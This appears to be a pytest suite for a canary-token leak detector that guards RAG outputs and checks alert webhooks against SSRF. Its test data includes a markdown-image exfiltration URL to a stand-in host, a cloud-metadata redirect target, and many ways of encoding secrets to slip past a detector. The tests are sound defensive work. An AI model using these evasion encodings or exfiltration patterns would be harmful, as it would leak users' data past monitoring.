"""Regression tests for core encoding bypass, SSRF, and async response close."""

import base64
import io
import json
import socket
import textwrap
import urllib.error
import urllib.request
from email.message import Message
from unittest.mock import MagicMock, patch

import pytest

from src.raguard.config import RAGuardConfig
from src.raguard.core import _WEBHOOK_OPENER, CanaryMiddleware


def _addrinfo(ip: str, family: int = socket.AF_INET) -> list:
    return [(family, socket.SOCK_STREAM, 6, "", (ip, 0))]


# --- Audit A: Encoding bypass inside prose ---


def test_b64_with_prose_prefix_blocked():
    """Audit A: Base64-encoded token preceded by prose is detected."""
    mw = CanaryMiddleware(decode_response=True)
    token = mw.generate_token("s1")
    encoded = base64.b64encode(f"secret={token}".encode()).decode()
    assert mw.is_safe(f"Summary: {encoded}", "s1") is False


def test_newline_wrapped_b64_blocked():
    """Audit A: 76-column newline-wrapped Base64 payload is detected."""
    mw = CanaryMiddleware(decode_response=True)
    token = mw.generate_token("s2")
    raw = ("Padding context before token. " * 3 + f"Token: {token}").encode()
    wrapped = "\n".join(textwrap.wrap(base64.b64encode(raw).decode(), 76))
    assert mw.is_safe(f"Report:\n{wrapped}\nDone.", "s2") is False


def test_urlsafe_b64_blocked():
    """Audit A: URL-safe Base64 (- and _) inside prose is detected."""
    mw = CanaryMiddleware(decode_response=True)
    token = mw.generate_token("s3")
    # Include bytes that produce '+' and '/' in standard b64 ('-' and '_' in urlsafe)
    payload = b"\xfb\xff\xbf" + token.encode() + b"\xfb\xff"
    encoded = base64.urlsafe_b64encode(payload).decode().rstrip("=")
    assert "-" in encoded or "_" in encoded
    assert mw.is_safe(f"Link: {encoded}", "s3") is False


def test_hex_with_prose_prefix_blocked():
    """Audit A: Hex-encoded token preceded by prose is detected."""
    mw = CanaryMiddleware(decode_response=True)
    token = mw.generate_token("s4")
    hex_payload = token.encode().hex()
    assert mw.is_safe(f"Here: {hex_payload}", "s4") is False


def test_hex_adjacent_to_hex_looking_prose_words_blocked():
    """Audit A: Hex-looking prose words ('cafe a dead') do not break hex decode."""
    mw = CanaryMiddleware(decode_response=True)
    token = mw.generate_token("s5")
    hex_payload = token.encode().hex()
    assert mw.is_safe(f"cafe a dead {hex_payload}", "s5") is False

    spaced_hex = " ".join(hex_payload[i : i + 2] for i in range(0, len(hex_payload), 2))
    assert mw.is_safe(f"a {spaced_hex}", "s5") is False


def test_benign_prose_long_words_git_sha_uuid_not_flagged():
    """Audit A: Benign prose with long words, git SHAs, and UUIDs is not flagged."""
    mw = CanaryMiddleware(decode_response=True)
    mw.generate_token("s6")
    benign = (
        "Commit a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2 fixed "
        "internationalization for request 550e8400-e29b-41d4-a716-446655440000."
    )
    assert mw.is_safe(benign, "s6") is True


def test_decode_response_false_unchanged():
    """Audit A: With decode_response=False, encoded tokens in prose are not decoded."""
    mw = CanaryMiddleware(decode_response=False)
    token = mw.generate_token("s7")
    encoded = base64.b64encode(token.encode()).decode()
    hex_payload = token.encode().hex()
    assert mw.is_safe(f"Summary: {encoded} / {hex_payload}", "s7") is True


# --- Audit B: SSRF DNS resolution & redirect blocking ---


@pytest.mark.parametrize(
    ("host", "resolved_ip", "family"),
    [
        ("localhost", "127.0.0.1", socket.AF_INET),
        ("internal.corp", "10.0.0.5", socket.AF_INET),
        ("metadata.google.internal", "169.254.169.254", socket.AF_INET),
        ("ipv6-loopback.local", "::1", socket.AF_INET6),
        ("mapped.local", "::ffff:127.0.0.1", socket.AF_INET6),
        ("linklocal.local", "fe80::1%eth0", socket.AF_INET6),
        ("unspecified.local", "0.0.0.0", socket.AF_INET),
        ("multicast.local", "224.0.0.1", socket.AF_INET),
    ],
)
def test_dns_resolving_to_unsafe_ip_blocked(host, resolved_ip, family):
    """Audit B: Hostnames resolving to unsafe IPs are blocked."""
    mw = CanaryMiddleware(
        config=RAGuardConfig(alert_webhook_url=f"https://{host}/hook")
    )
    with patch(
        "src.raguard.core.socket.getaddrinfo",
        return_value=_addrinfo(resolved_ip, family),
    ):
        assert mw._is_safe_webhook_target(f"https://{host}/hook") is False


def test_public_resolving_host_allowed():
    """Audit B: Hostname resolving solely to a public IP is allowed."""
    mw = CanaryMiddleware(
        config=RAGuardConfig(alert_webhook_url="https://hooks.example.com/alert")
    )
    with patch(
        "src.raguard.core.socket.getaddrinfo",
        return_value=_addrinfo("93.184.216.34"),
    ):
        assert mw._is_safe_webhook_target("https://hooks.example.com/alert") is True


def test_getaddrinfo_oserror_blocked():
    """Audit B: DNS resolution failure (OSError) is treated as unsafe."""
    mw = CanaryMiddleware(
        config=RAGuardConfig(
            alert_webhook_url="https://nonexistent.example.invalid/hook"
        )
    )
    with patch(
        "src.raguard.core.socket.getaddrinfo",
        side_effect=socket.gaierror("Name or service not known"),
    ):
        assert (
            mw._is_safe_webhook_target("https://nonexistent.example.invalid/hook")
            is False
        )


def test_redirect_is_not_followed():
    """Audit B: _WEBHOOK_OPENER refuses HTTP 302 redirects instead of following them."""
    headers = Message()
    headers["Location"] = "http://169.254.169.254/latest/meta-data/"
    resp_302 = urllib.response.addinfourl(
        io.BytesIO(b""), headers, "https://hooks.example.com/alert", code=302
    )
    resp_302.msg = "Found"

    req = urllib.request.Request("https://hooks.example.com/alert", method="POST")
    with patch.object(
        urllib.request.HTTPSHandler, "https_open", return_value=resp_302
    ) as mock_open:
        with pytest.raises(urllib.error.HTTPError) as exc_info:
            _WEBHOOK_OPENER.open(req, timeout=5)
        assert exc_info.value.code == 302
        assert mock_open.call_count == 1
        exc_info.value.close()


# --- Audit X3: Async webhook response closed ---


@pytest.mark.asyncio
async def test_async_webhook_response_closed():
    """Audit X3: Async webhook delivery closes the HTTP response via context manager."""
    mw = CanaryMiddleware(
        config=RAGuardConfig(alert_webhook_url="https://hooks.example.com/alert")
    )
    token = mw.generate_token("async_close")
    mock_resp = MagicMock()
    mock_resp.status = 200

    with (
        patch(
            "src.raguard.core.socket.getaddrinfo",
            return_value=_addrinfo("93.184.216.34"),
        ),
        patch("src.raguard.core._WEBHOOK_OPENER.open") as mock_open,
    ):
        mock_open.return_value.__enter__.return_value = mock_resp
        result = await mw.is_safe_async(f"Leaked: {token}", "async_close")

    assert result is False
    mock_open.return_value.__enter__.assert_called_once()
    mock_open.return_value.__exit__.assert_called_once()


# --- Deterministic Bypass Fixes & Unique Token Per Chunk ---


def test_b64_after_many_prose_words_not_starved():
    """65+ long English words before Base64 payload must not starve detection."""
    mw = CanaryMiddleware(decode_response=True)
    token = mw.generate_token("b64_starve")
    long_words = " ".join(
        [
            "configuration",
            "authentication",
            "documentation",
            "internationalization",
            "implementation",
        ]
        * 14
    )
    encoded = base64.b64encode(f"leaked={token}".encode()).decode()
    assert mw.is_safe(f"{long_words} payload: {encoded}", "b64_starve") is False


@pytest.mark.parametrize("prefix_len", [4, 5, 6, 7])
def test_unpunctuated_prose_before_wrapped_b64(prefix_len):
    """Unpunctuated prose glued to wrapped Base64 works across mod-4 offsets."""
    mw = CanaryMiddleware(decode_response=True)
    token = mw.generate_token("b64_align")
    prefix = "A" * prefix_len
    wrapped = "\n".join(
        textwrap.wrap(base64.b64encode(f"secret={token}".encode()).decode(), 16)
    )
    assert mw.is_safe(f"{prefix}\n{wrapped}\nDone", "b64_align") is False


def test_spaced_b64_detected():
    """Whitespace-split Base64 is collapsed and decoded."""
    mw = CanaryMiddleware(decode_response=True)
    token = mw.generate_token("b64_spaced")
    b64 = base64.b64encode(token.encode()).decode()
    spaced = " ".join(b64)
    assert mw.is_safe(f"Data: {spaced}", "b64_spaced") is False


def test_case_folded_alphanumeric_detected_by_default():
    """Case-folded alphanumeric leaks are caught with decode_response=False."""
    mw = CanaryMiddleware(decode_response=False)
    token = mw.generate_token("case_fold")
    assert mw.is_safe(f"SECRET: {token.upper()}", "case_fold") is False
    assert mw.is_safe(f"secret: {token.lower()}", "case_fold") is False


@pytest.mark.parametrize(
    "joiner",
    ["\n", "\t", "-", ".", "**", "\u200b"],
)
def test_delimiter_split_token_detected(joiner):
    """Tokens split by newlines, tabs, punctuation, markdown, or ZW chars are caught."""
    mw = CanaryMiddleware(decode_response=True)
    token = mw.generate_token("split_delim")
    obfuscated = joiner.join(token)
    assert mw.is_safe(f"Split: {obfuscated}", "split_delim") is False


def test_stealth_split_by_spaces_detected():
    """Stealth zero-width tokens interspersed with spaces/prose are caught."""
    mw = CanaryMiddleware(stealth_mode=True, token_length=16, decode_response=True)
    token = mw.generate_token("stealth_split")
    spaced = " ".join(token)
    assert mw.is_safe(f"Hidden: {spaced}", "stealth_split") is False


def test_unicode_nfkc_url_and_html_entity_detected():
    """Fullwidth NFKC, single/double URL-encoding, and HTML entities are caught."""
    import html as html_lib
    from urllib.parse import quote

    mw = CanaryMiddleware(decode_response=True)
    token = mw.generate_token("canon")

    # Fullwidth Latin (ASCII + 0xFEE0)
    fullwidth = "".join(chr(ord(c) + 0xFEE0) for c in token)
    assert mw.is_safe(f"FW: {fullwidth}", "canon") is False

    # URL percent-encoded in markdown image exfiltration (single and double)
    pct_once = "".join(f"%{ord(c):02x}" for c in token)
    pct_twice = quote(pct_once, safe="")
    assert mw.is_safe(f"![x](https://evil.test/?d={pct_once})", "canon") is False
    assert mw.is_safe(f"![x](https://evil.test/?d={pct_twice})", "canon") is False

    # HTML numeric/hex entities
    dec_entities = "".join(f"&#{ord(c)};" for c in token)
    hex_entities = "".join(f"&#x{ord(c):x};" for c in token)
    assert mw.is_safe(dec_entities, "canon") is False
    assert mw.is_safe(hex_entities, "canon") is False
    assert html_lib.unescape(dec_entities) == token


@pytest.mark.parametrize(
    "formatter",
    [
        lambda h: " ".join(f"0x{h[i : i + 2]}" for i in range(0, len(h), 2)),
        lambda h: "".join(f"\\x{h[i : i + 2]}" for i in range(0, len(h), 2)),
        lambda h: ":".join(h[i : i + 2] for i in range(0, len(h), 2)),
        lambda h: "-".join(h[i : i + 2] for i in range(0, len(h), 2)),
    ],
)
def test_hex_delimiter_variants_detected(formatter):
    """Hex payloads with 0x, \\x, colon, and hyphen delimiters are caught."""
    mw = CanaryMiddleware(decode_response=True)
    token = mw.generate_token("hex_vars")
    payload = formatter(token.encode().hex())
    assert mw.is_safe(f"Dump: {payload}", "hex_vars") is False


def test_chained_encodings_detected():
    """Chained encodings (reversed Base64, Base64 of reversed, URL+B64, ROT13+rev)."""
    import codecs
    from urllib.parse import quote

    mw = CanaryMiddleware(decode_response=True)
    token = mw.generate_token("chained")

    b64_rev_outer = base64.b64encode(token.encode()).decode()[::-1]
    b64_rev_inner = base64.b64encode(token[::-1].encode()).decode()
    url_b64 = quote(base64.b64encode(token.encode()).decode(), safe="")
    rot13_rev = codecs.encode(token, "rot_13")[::-1]

    assert mw.is_safe(f"1: {b64_rev_outer}", "chained") is False
    assert mw.is_safe(f"2: {b64_rev_inner}", "chained") is False
    assert mw.is_safe(f"3: {url_b64}", "chained") is False
    assert mw.is_safe(f"4: {rot13_rev}", "chained") is False


def test_json_unicode_escapes_detected():
    """Literal \\uXXXX JSON escapes for stealth and alphanumeric tokens are caught."""
    mw_stealth = CanaryMiddleware(stealth_mode=True, token_length=16)
    zw_tok = mw_stealth.generate_token("json_zw")
    escaped_zw = json.dumps({"text": f"hi {zw_tok}"})
    assert "\\u200" in escaped_zw or "\\ufeff" in escaped_zw
    assert mw_stealth.is_safe(escaped_zw, "json_zw") is False

    mw_alpha = CanaryMiddleware()
    alnum_tok = mw_alpha.generate_token("json_alnum")
    escaped_alnum = "".join(f"\\u{ord(c):04x}" for c in alnum_tok)
    assert mw_alpha.is_safe(f'{{"out": "{escaped_alnum}"}}', "json_alnum") is False


def test_unique_token_per_chunk_core():
    """unique_token_per_chunk gives each chunk its own token and skips empty lists."""
    mw = CanaryMiddleware(config=RAGuardConfig(unique_token_per_chunk=True))
    assert mw.inject([], "empty_s") == []
    assert mw._store.get_tokens("empty_s") == []
    assert mw.metrics.tokens_generated == 0

    chunks = mw.inject(["chunk A", "chunk B", "chunk C"], "multi_s")
    tokens = mw._store.get_tokens("multi_s")
    assert len(tokens) == 3
    assert len(set(tokens)) == 3
    for chunk, tok in zip(chunks, tokens, strict=True):
        assert tok in chunk
    assert mw.is_safe(f"Leak from second: {tokens[1]}", "multi_s") is False


def test_unique_token_per_chunk_fail_open():
    """Store failure during multi-token inject respects fail_open=True."""

    class _BoomStore:
        def add_token(self, session_id, token):
            raise RuntimeError("boom")

        def add_tokens(self, session_id, tokens):
            raise RuntimeError("boom")

        def get_tokens(self, session_id):
            return []

        def has_token_in(self, session_id, text):
            return False

        def clear_session(self, session_id):
            pass

    mw = CanaryMiddleware(
        config=RAGuardConfig(unique_token_per_chunk=True, fail_open=True),
        store=_BoomStore(),
    )
    assert mw.inject(["a", "b"], "s1") == ["a", "b"]
    assert mw.metrics.tokens_generated == 0


def test_token_wrapper_validation():
    """token_wrapper rejects missing {token} and unescaped braces."""
    from pydantic import ValidationError

    with pytest.raises(ValidationError, match="\\{token\\}"):
        RAGuardConfig(token_wrapper="no_placeholder")
    with pytest.raises(ValidationError, match="Invalid token_wrapper"):
        RAGuardConfig(token_wrapper='{"t": "{token}"}')


@pytest.mark.asyncio
async def test_decode_response_metrics_and_webhook_parity():
    """decode_response=True hits increment metrics and trigger webhook sync & async."""
    mw = CanaryMiddleware(
        config=RAGuardConfig(
            decode_response=True,
            alert_webhook_url="https://hooks.example.com/alert",
        )
    )
    tok = mw.generate_token("dec_hook")
    b64 = base64.b64encode(tok.encode()).decode()

    with (
        patch(
            "src.raguard.core.socket.getaddrinfo",
            return_value=_addrinfo("93.184.216.34"),
        ),
        patch("src.raguard.core._WEBHOOK_OPENER.open") as mock_open,
    ):
        mock_open.return_value.__enter__.return_value = MagicMock(status=200)
        assert mw.is_safe(f"Encoded: {b64}", "dec_hook") is False
        assert await mw.is_safe_async(f"Encoded: {b64}", "dec_hook") is False

    assert mw.metrics.scans_blocked == 2
    assert mw.metrics.webhook_successes == 2
    assert mock_open.call_count == 2
